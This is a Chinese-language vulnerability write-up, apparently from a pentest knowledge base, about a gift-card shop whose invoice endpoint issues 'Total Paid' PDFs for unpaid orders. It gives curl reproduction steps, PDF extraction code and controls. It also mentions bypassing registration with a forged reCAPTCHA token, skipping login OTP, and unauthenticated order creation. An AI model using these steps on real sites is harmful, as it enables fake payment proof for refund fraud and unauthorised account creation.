# 礼品卡电商发票 PDF：未支付订单出具「Total Paid」，商品行价恒 $0.00

> 环境占位：`B=https://<target>`。Next.js + NextAuth + MongoDB(Mongoose)，发票由 pdf-lib 服务端生成。
> 同端点另有 ORM/PDF 库指纹条目（kb#1149），本条只讲**发票语义/计价源**缺陷，两者不重复。

## 一、前置条件

1. 任意自助注册账号并拿到 NextAuth Web 会话（`__Secure-next-auth.session-token`）。零成本：`POST /api/register` 传伪造 `recaptchaToken`，`/api/auth/callback/credentials` 省略/乱填 otp 即可（kb#835 / kb#996）。
2. 一个真实在售 `productId`（24 位 hex，从商品页或前端 bundle 取）。
3. 至少一笔**属于该账号邮箱**的订单，且已知其 **24 位 ObjectId `_id`**。
   - 下单本身往往零鉴权（`POST /api/orders`），订单归属由请求体 `email` 决定（kb#947 / kb#959）。
4. 订单处于未付态：`payment_status=init` 或 `pending`，`payment_link` 为 null / 从未被打开。
5. **必须用 24 位 ObjectId**；8 位 `order_id` 会走 Mongoose CastError 500（kb#1149），这是最常见的“取不到发票”原因。
6. 全程 `curl --noproxy '*'`（或 `requests trust_env=False`）直连；平台代理对该站 TLS 会报 SSLEOFError。

## 二、复现步骤

### 1) 建一笔未付自有单

```bash
B=https://<target>
curl -sS --noproxy '*' -X POST "$B/api/orders" -H 'Content-Type: application/json' --data '{
  "cartItems":[{"productId":"<24位hex>","productValue":"<商品名>","productQuantity":1,"productType":"fixed","amount":null}],
  "email":"<自有邮箱>","region":"WW","acceptedTerms":true,"termsVersion":"v1","methods":"android app"
}'
# 200 {"message":"order created successfully","data":{"order_id":"8CD2D208"}}
```

### 2) 回读订单，确认未付态并取 24 位 `_id`

```bash
curl -sS --noproxy '*' "$B/api/orders/<8位order_id>"
# 200 {"order_id":"...","payment_status":"init","payment_gateway":"android app",
#      "payment_amount_usd":1.224,"payment_link":null,"_id":"<24位ObjectId>", ...}
```

判据：`payment_status` ∈ {init, pending} 且 `payment_link` 为 null 或从未被打开。

### 3) 带会话取发票（注意用 ObjectId）

```bash
curl -sS --noproxy '*' -b jar.txt -D hdr.txt -o inv.pdf -w '%{http_code} %{size_download}\n' \
  "$B/api/orders/<24位ObjectId>/invoice"
# 200 13509  content-type: application/pdf  %PDF-1.7
```

### 4) 解 FlateDecode 抽文本

```python
import re, zlib
d = open('inv.pdf','rb').read()
txt = b''.join(zlib.decompress(m) for m in re.findall(rb'stream\r?\n(.*?)\r?\nendstream', d, re.S))
print(txt.decode('latin1'))
```

期望文本（未付单）：

```
Invoice: INV-<order_id> | Date: <date> | Order: <order_id> | Bill To: | Email: <自有邮箱>
Product | Price | Qty | Total
undefined <商品名> | $0.00 | $0.00
Subtotal: | $0.00
Processing Fee: | $1.22
Total Paid: | $1.22
```

## 三、判据（三条同时成立才算）

| # | 观察 | 含义 |
|---|---|---|
| a | 订单 `payment_status=init/pending`、`payment_link` null/未访问、实际零支付 | 前置：确为未付单 |
| b | PDF 出现 `Total Paid: | $X`，X 与该单 `payment_amount_usd` 对应（例 1.20 / 1.22） | 未付即出具「已付」凭证 |
| c | 商品行 `Price=$0.00`、`Subtotal=$0.00`，全部金额只记在 `Processing Fee` 行；商品名恒带 `undefined ` 前缀 | 发票计价源与订单金额解耦（两套独立计价） |

批量复现时 8/8 张发票应逐项同形，仅 INV 号/Order 号/Fee 金额不同（fee 随 `payment_amount_usd` 变，商品行恒 $0.00）。

## 四、阴性对照（必须同轮做，否则无法定性）

```bash
# a) 匿名：应 401 —— 证明鉴权在查询之前
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/api/orders/<24位ObjectId>/invoice"
# 401 {"error":"Unauthorized"} 24B

# b) 他人单（用另一个自建账号的会话去打）：应 403
# 403 {"error":"Forbidden"} 21B
```

→ 访问控制/归属校验在位，本条不是 IDOR，缺陷**仅在发票语义与计价源**。

## 五、影响与边界（为什么 low）

- **不产生交付物**：8/8 张发票文本中 card/cardCode/serial/pin/voucher 关键字命中数 = 0，本条不是取码通道。
- **不是支付校验绕过**：发票是只读渲染，不写库、不改 `payment_status`（回读恒 init/pending）。
- **实际危害是单据语义**：未付订单可获得声明「Total Paid」的 PDF。若下游客服/退款/补发/争议流程以发票为凭证，该 PDF 构成可信的伪已付证明；金额小但机制对任意商品/任意金额通用。
- 归类 business-logic / 数据完整性，非资金或访问控制缺陷。

## 六、证伪条件

1. 某张发票 `Product Price` 或 `Subtotal` 非 `$0.00` → 计价解耦不成立；
2. 未付单发票不出现 `Total Paid` 字样，或该金额与 `payment_amount_usd` 不等 → 「未付即已付」不成立；
3. 商品名不含 `undefined` → 字段拼装缺陷不成立（注意：该前缀在全站常规 fixed 商品上均出现，不是某个特殊商品个例）；
4. 匿名也能生成发票（若匿名可出 Paid 凭证则性质升级为访问控制缺陷）→ 实测 401 排除。

## 七、失败常见原因

1. **拿 8 位 `order_id` 打 invoice** → 500 `Cast to ObjectId failed ... for model "Orders"`；必须用订单回读里的 24 位 `_id`。
2. **没带会话** → 恒 401；`__Secure-` 前缀 cookie 只在 https 下发，必须 https + cookie jar。
3. **打的是他人订单** → 403，看不到 PDF；本缺陷只在自有订单上成立。
4. **订单已支付/已交付** → 发票语义问题被真实付款掩盖；必须用 `payment_status=init/pending` 的未付单。
5. **走了本机代理** → 该站常见 TLS SSLEOFError / 响应被改写，直接造成漏判；全程 `--noproxy '*'`。
6. **PDF 文本抽不出来** → 只处理了 `/Type /Page` 或没解 FlateDecode；按上面正则遍历所有 `stream...endstream` 并 `zlib.decompress`，个别块可能不是 zlib，需 try/except 跳过。

## 八、关联

- kb#1149：同一 invoice 端点的 Mongoose CastError / pdf-lib WinAnsi 指纹（info-leak，不同利用点）。
- kb#865：同站下单接口 `order_description` 客户端可控（定价与描述解耦），本条是同一「计价源解耦」根因在发票域的另一种表现。
- kb#947 / kb#959：零鉴权建单与 email 字面量归属键，用于低成本造自有未付单。